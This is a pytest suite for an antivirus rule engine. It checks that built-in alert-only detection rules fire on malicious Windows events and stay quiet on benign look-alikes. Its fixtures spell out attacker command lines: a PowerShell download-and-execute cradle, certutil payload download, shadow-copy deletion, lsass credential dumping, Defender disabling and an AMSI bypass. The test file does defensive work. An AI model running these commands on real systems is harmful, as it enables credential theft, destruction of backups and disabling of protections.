"""Active-defence coverage for the Partner Loader immutable built-in rules.

Every built-in rule must be conservative (alert-only), schema-validated and
usable together with partner rules.  These tests pin positive and benign
behaviour for the expanded catalog and the two rule fields that expose
parent-process ancestry (``subject.parent_image``) and thread identity
(``object.thread_id``).
"""
from __future__ import annotations

import pytest

from dreamav.ipc import protocol as p
from dreamav.partner import builtins as b
from dreamav.partner.backend import normalize_raw_event
from dreamav.partner.engine import evaluate_rule, validate_rule_for_loader
from dreamav.partner.wesp_runtime import wesp_event_context


def _ctx(event: str, *, subject=None, obj=None, source="wesp"):
    return {"event": event, "source": source, "category": "process",
            "action": "observed", "subject": dict(subject or {}),
            "object": dict(obj or {})}


def _matched_ids(ctx):
    return {rule["id"] for rule in b.match_builtin_rules(ctx)}


# ---------------------------------------------------------------------------
# Rule vocabulary + engine indexing
# ---------------------------------------------------------------------------
def test_rule_fields_cover_parent_image_and_thread_id():
    assert "subject.parent_image" in p.RULE_FIELD_PATHS
    assert "object.thread_id" in p.RULE_FIELD_PATHS

    parent_rule = validate_rule_for_loader({
        "schema": "dreamav.rule.v1", "id": "partner.alpha.parent_rule",
        "title": "parent chain", "severity": "high", "action_hint": "alert",
        "events": ["process_create"],
        "condition": {"all": [
            {"field": "subject.parent_image", "op": "iregex",
             "value": r"\\(?:winword|excel)\.exe$"},
            {"field": "subject.image", "op": "iregex",
             "value": r"\\cmd\.exe$"},
        ]},
    })
    assert evaluate_rule(parent_rule, _ctx(
        "process_create",
        subject={"image": r"C:\Windows\System32\cmd.exe",
                 "parent_image": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"},
    )) is True
    assert evaluate_rule(parent_rule, _ctx(
        "process_create",
        subject={"image": r"C:\Windows\System32\cmd.exe",
                 "parent_image": r"C:\Windows\explorer.exe"},
    )) is False

    thread_rule = validate_rule_for_loader({
        "schema": "dreamav.rule.v1", "id": "partner.alpha.thread_rule",
        "title": "thread id", "severity": "medium", "action_hint": "alert",
        "events": ["thread_create"],
        "condition": {"field": "object.thread_id", "op": "gt", "value": 0},
    })
    assert evaluate_rule(thread_rule, _ctx("thread_create", obj={"thread_id": 4321})) is True
    assert evaluate_rule(thread_rule, _ctx("thread_create", obj={"thread_id": 0})) is False


def test_builtin_catalog_is_validated_alert_only_and_indexed():
    rules = b.builtin_rules()
    ids = [rule["id"] for rule in rules]
    assert len(ids) == len(set(ids)) == 33
    assert all(rule_id.startswith("builtin.") for rule_id in ids)
    assert all(rule["enforcement"] == "alert" for rule in rules)
    assert all(rule["enabled"] is True for rule in rules)
    public = b.public_builtin_rules()
    assert len(public) == 33
    assert all(row["immutable"] is True and row["source"] == "builtin" for row in public)

    index = b.builtin_rules_by_event(rules)
    for rule in rules:
        for event_name in rule["events"]:
            assert rule in index[event_name]
    for event_name, indexed in index.items():
        assert all(event_name in rule["events"] for rule in indexed)

    # The catalog is cached immutably: caller mutations cannot leak back.
    mutated = b.builtin_rules()
    mutated[0]["enforcement"] = "record"
    mutated[0]["title"] = "tampered"
    fresh = b.builtin_rules()
    assert fresh[0]["enforcement"] == "alert"
    assert fresh[0]["title"] != "tampered"


# ---------------------------------------------------------------------------
# Positive coverage for every expanded built-in rule
# ---------------------------------------------------------------------------
_POSITIVE_CASES = [
    ("builtin.registry.appinit_dlls", _ctx(
        "reg_set_value",
        obj={"registry_path": r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows",
             "value_name": "AppInit_DLLs"})),
    ("builtin.registry.lsa_packages", _ctx(
        "reg_set_value",
        obj={"registry_path": r"\REGISTRY\MACHINE\SYSTEM\CurrentControlSet\Control\Lsa",
             "value_name": "Security Packages"})),
    ("builtin.registry.uac_policy_tamper", _ctx(
        "reg_set_value",
        obj={"registry_path": r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System",
             "value_name": "EnableLUA"})),
    ("builtin.registry.hive_load_restore", _ctx(
        "reg_load_key", obj={"registry_path": r"\REGISTRY\A\{guid}\hive"})),
    ("builtin.process.temp_execution", _ctx(
        "process_create", subject={"image": r"C:\Users\u\AppData\Local\Temp\evil.exe"})),
    ("builtin.process.office_shell", _ctx(
        "process_create",
        subject={"image": r"C:\Windows\System32\cmd.exe",
                 "parent_image": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"})),
    ("builtin.process.reader_shell", _ctx(
        "process_create",
        subject={"image": r"C:\Windows\System32\mshta.exe",
                 "parent_image": r"C:\Program Files\Adobe\Acrobat DC\Acrobat\Acrobat.exe"})),
    ("builtin.process.browser_shell", _ctx(
        "process_create",
        subject={"image": r"C:\Windows\System32\powershell.exe",
                 "parent_image": r"C:\Program Files\Google\Chrome\Application\chrome.exe"})),
    ("builtin.process.critical_system_shell", _ctx(
        "process_create",
        subject={"image": r"C:\Windows\System32\cmd.exe",
                 "parent_image": r"C:\Windows\System32\lsass.exe"})),
    ("builtin.process.security_process_terminate", _ctx(
        "process_terminate",
        subject={"image": r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe"})),
    ("builtin.image.startup_folder_load", _ctx(
        "process_load_image",
        obj={"path": r"C:\Users\u\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\evil.dll"})),
    ("builtin.command.encoded_powershell", _ctx(
        "process_create",
        subject={"image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                 "command_line": "powershell.exe -NoProfile -EncodedCommand SQBFAFgA"})),
    ("builtin.command.powershell_download", _ctx(
        "process_create",
        subject={"command_line": "powershell -Command \"IEX (New-Object Net.WebClient).DownloadString('http://x/a')\""})),
    ("builtin.command.powershell_hidden_bypass", _ctx(
        "process_create",
        subject={"command_line": "powershell.exe -w hidden -ExecutionPolicy Bypass -File a.ps1"})),
    ("builtin.command.powershell_hidden_bypass", _ctx(
        "process_create",
        subject={"command_line": "pwsh -ExecutionPolicy Bypass -WindowStyle Hidden -File a.ps1"})),
    ("builtin.command.recovery_tamper", _ctx(
        "process_create",
        subject={"command_line": "vssadmin.exe delete shadows /all /quiet"})),
    ("builtin.command.credential_dump", _ctx(
        "process_create",
        subject={"command_line": "procdump64.exe -ma lsass.exe lsass.dmp"})),
    ("builtin.command.defender_tamper", _ctx(
        "process_create",
        subject={"command_line": 'powershell -Command "Set-MpPreference -DisableRealtimeMonitoring $true"'})),
    ("builtin.command.defender_tamper", _ctx(
        "process_create",
        subject={"command_line": "sc.exe config WinDefend start= disabled"})),
    ("builtin.command.amsi_bypass", _ctx(
        "process_create",
        subject={"command_line": 'powershell -Command "[Ref].Assembly.GetType(\'System.Management.Automation.AmsiUtils\')"'})),
    ("builtin.command.lolbin_download_execute", _ctx(
        "process_create",
        subject={"command_line": "certutil.exe -urlcache -split -f http://x/a.exe a.exe"})),
    ("builtin.command.scheduled_task_abuse", _ctx(
        "process_create",
        subject={"command_line": 'schtasks.exe /create /tn Updater /tr "powershell.exe -c calc" /sc onlogon'})),
    ("builtin.file.startup_folder_write", _ctx(
        "file_write",
        obj={"path": r"C:\Users\u\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\run.vbs"})),
    ("builtin.file.hosts_tamper", _ctx(
        "file_write", obj={"path": r"C:\Windows\System32\drivers\etc\hosts"})),
    ("builtin.thread.remote_thread_create", _ctx(
        "thread_create", obj={"thread_id": 77, "remote": True, "flags": 1})),
    ("builtin.handle.lsass_access", _ctx(
        "ob_create_handle",
        obj={"target_image": r"C:\Windows\System32\lsass.exe", "desired_access": 0x1010})),
    ("builtin.handle.critical_process_write", _ctx(
        "ob_duplicate_handle",
        obj={"target_image": r"C:\Windows\System32\winlogon.exe", "desired_access": 0x20})),
    ("builtin.boot.user_writable_driver", _ctx(
        "boot_load_driver", obj={"path": r"C:\Users\Public\drivers\evil.sys"})),
    # Existing baseline rules still fire after the expansion.
    ("builtin.registry.run_persistence", _ctx(
        "reg_set_value", obj={"registry_path": r"\REGISTRY\USER\S-1-5-21\Software\Microsoft\Windows\CurrentVersion\Run",
                              "value_name": "Updater"})),
    ("builtin.registry.winlogon_tamper", _ctx(
        "reg_set_value", obj={"registry_path": r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon",
                              "value_name": "Userinit"})),
    ("builtin.registry.ifeo_hijack", _ctx(
        "reg_create_key", obj={"registry_path": r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe"})),
    ("builtin.registry.defender_exclusion", _ctx(
        "reg_delete_value", obj={"registry_path": r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths",
                                 "value_name": r"C:\Temp"})),
    ("builtin.registry.services_persistence", _ctx(
        "reg_set_value", obj={"registry_path": r"\REGISTRY\MACHINE\SYSTEM\CurrentControlSet\Services\EvilSvc",
                              "value_name": "ImagePath"})),
    ("builtin.process.public_execution", _ctx(
        "process_create", subject={"image": r"C:\Users\Public\payload.exe"})),
    ("builtin.image.public_load", _ctx(
        "process_load_image", obj={"path": r"C:\Users\Public\evil.dll"})),
]


@pytest.mark.parametrize("expected_rule,ctx", _POSITIVE_CASES,
                         ids=[f"{rule}-{index}" for index, (rule, _ctx) in
                              enumerate(_POSITIVE_CASES)])
def test_builtin_rule_positive(expected_rule, ctx):
    assert expected_rule in _matched_ids(ctx)


def test_every_builtin_rule_has_a_positive_case():
    assert {rule["id"] for rule in b.builtin_rules()} == {rule for rule, _ in _POSITIVE_CASES}


# ---------------------------------------------------------------------------
# Benign look-alikes must not trigger the expanded rules
# ---------------------------------------------------------------------------
_BENIGN_CASES = [
    _ctx("process_create", subject={"image": r"C:\Windows\System32\notepad.exe",
                                    "parent_image": r"C:\Windows\explorer.exe",
                                    "command_line": r"notepad.exe C:\Users\u\Documents\a.txt"}),
    _ctx("process_create", subject={"image": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
                                    "parent_image": r"C:\Windows\explorer.exe",
                                    "command_line": '"WINWORD.EXE" /n'}),
    _ctx("process_create", subject={"image": r"C:\Windows\System32\cmd.exe",
                                    "parent_image": r"C:\Windows\explorer.exe",
                                    "command_line": "cmd.exe /c dir"}),
    _ctx("process_create", subject={"image": r"C:\Windows\System32\vssadmin.exe",
                                    "command_line": "vssadmin list shadows"}),
    _ctx("process_create", subject={"image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                                    "command_line": "powershell.exe -NoProfile -Command Get-Process"}),
    _ctx("process_create", subject={"command_line": "powershell.exe -w hidden -Command Get-Process"}),
    _ctx("process_create", subject={"command_line": "schtasks.exe /query /fo LIST"}),
    _ctx("process_create", subject={"command_line": "certutil.exe -hashfile foo.txt SHA256"}),
    _ctx("process_create", subject={"command_line": "reg save hklm\\software C:\\backup\\software.hiv"}),
    _ctx("reg_set_value", obj={"registry_path": r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows",
                               "value_name": "LoadAppInit_DLLsX"}),
    _ctx("reg_set_value", obj={"registry_path": r"\REGISTRY\MACHINE\SYSTEM\CurrentControlSet\Control\Lsa",
                               "value_name": "LmCompatibilityLevel"}),
    _ctx("reg_set_value", obj={"registry_path": r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System",
                               "value_name": "LegalNoticeText"}),
    _ctx("reg_delete_value", obj={"registry_path": r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
                                  "value_name": "LegacyApp"}),
    _ctx("process_terminate", subject={"image": r"C:\Windows\System32\notepad.exe"}),
    _ctx("file_write", obj={"path": r"C:\Users\u\Documents\notes.txt"}),
    _ctx("file_write", obj={"path": r"C:\Windows\System32\drivers\etc\hosts.bak"}),
    _ctx("process_load_image", obj={"path": r"C:\Windows\System32\user32.dll"}),
    _ctx("thread_create", obj={"thread_id": 12, "remote": False, "flags": 0}),
    _ctx("ob_create_handle", obj={"target_image": r"C:\Windows\System32\lsass.exe",
                                  "desired_access": 0x1000}),
    _ctx("ob_create_handle", obj={"target_image": r"C:\Windows\System32\winlogon.exe",
                                  "desired_access": 0x1000}),
    _ctx("boot_load_driver", obj={"path": r"C:\Windows\System32\drivers\ntfs.sys"}),
]


@pytest.mark.parametrize("ctx", _BENIGN_CASES, ids=[f"benign-{i}" for i in range(len(_BENIGN_CASES))])
def test_builtin_rule_benign_lookalikes_do_not_match(ctx):
    assert _matched_ids(ctx) == set()


# ---------------------------------------------------------------------------
# Normalization paths feed the new fields to the rule engine
# ---------------------------------------------------------------------------
def test_r0_and_wesp_context_feed_parent_image_and_thread_id():
    normalized = normalize_raw_event({
        "type": "process", "action": "observed", "process_id": 42,
        "parent_process_id": 7, "process_path": r"C:\Windows\System32\cmd.exe",
        "parent_image": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
        "command_line": "cmd.exe /c whoami", "time": 1, "time_iso": "",
    })
    assert normalized is not None
    assert normalized["subject"]["parent_image"].endswith("WINWORD.EXE")
    assert normalized["subject"]["command_line"] == "cmd.exe /c whoami"
    assert "builtin.process.office_shell" in _matched_ids(normalized)

    thread_event = normalize_raw_event({
        "type": "thread", "action": "observed", "process_id": 42,
        "process_path": r"C:\Windows\System32\notepad.exe", "thread_id": 99,
    })
    assert thread_event is not None and thread_event["object"]["thread_id"] == 99
    assert "builtin.thread.remote_thread_create" not in _matched_ids(thread_event)

    wesp_ctx = wesp_event_context({
        "event": "process_create", "pid": 43, "image": r"C:\Windows\System32\powershell.exe",
        "parent_image": r"C:\Program Files\Adobe\Acrobat DC\Acrobat\Acrobat.exe",
        "command_line": "powershell.exe -NoProfile -Command Get-Process",
    })
    assert wesp_ctx["subject"]["parent_image"].endswith("Acrobat.exe")
    assert "builtin.process.reader_shell" in _matched_ids(wesp_ctx)

    wesp_thread = wesp_event_context({
        "event": "thread_create", "pid": 44, "thread_id": 55,
        "image": r"C:\Windows\System32\notepad.exe", "remote": False, "flags": 0,
    })
    assert wesp_thread["object"]["thread_id"] == 55
    assert wesp_thread["object"]["remote"] is False
    assert "builtin.thread.remote_thread_create" not in _matched_ids(wesp_thread)
    wesp_remote = wesp_event_context({
        "event": "thread_create", "pid": 44, "thread_id": 56,
        "image": r"C:\Windows\System32\notepad.exe", "remote": True, "flags": 1,
    })
    assert "builtin.thread.remote_thread_create" in _matched_ids(wesp_remote)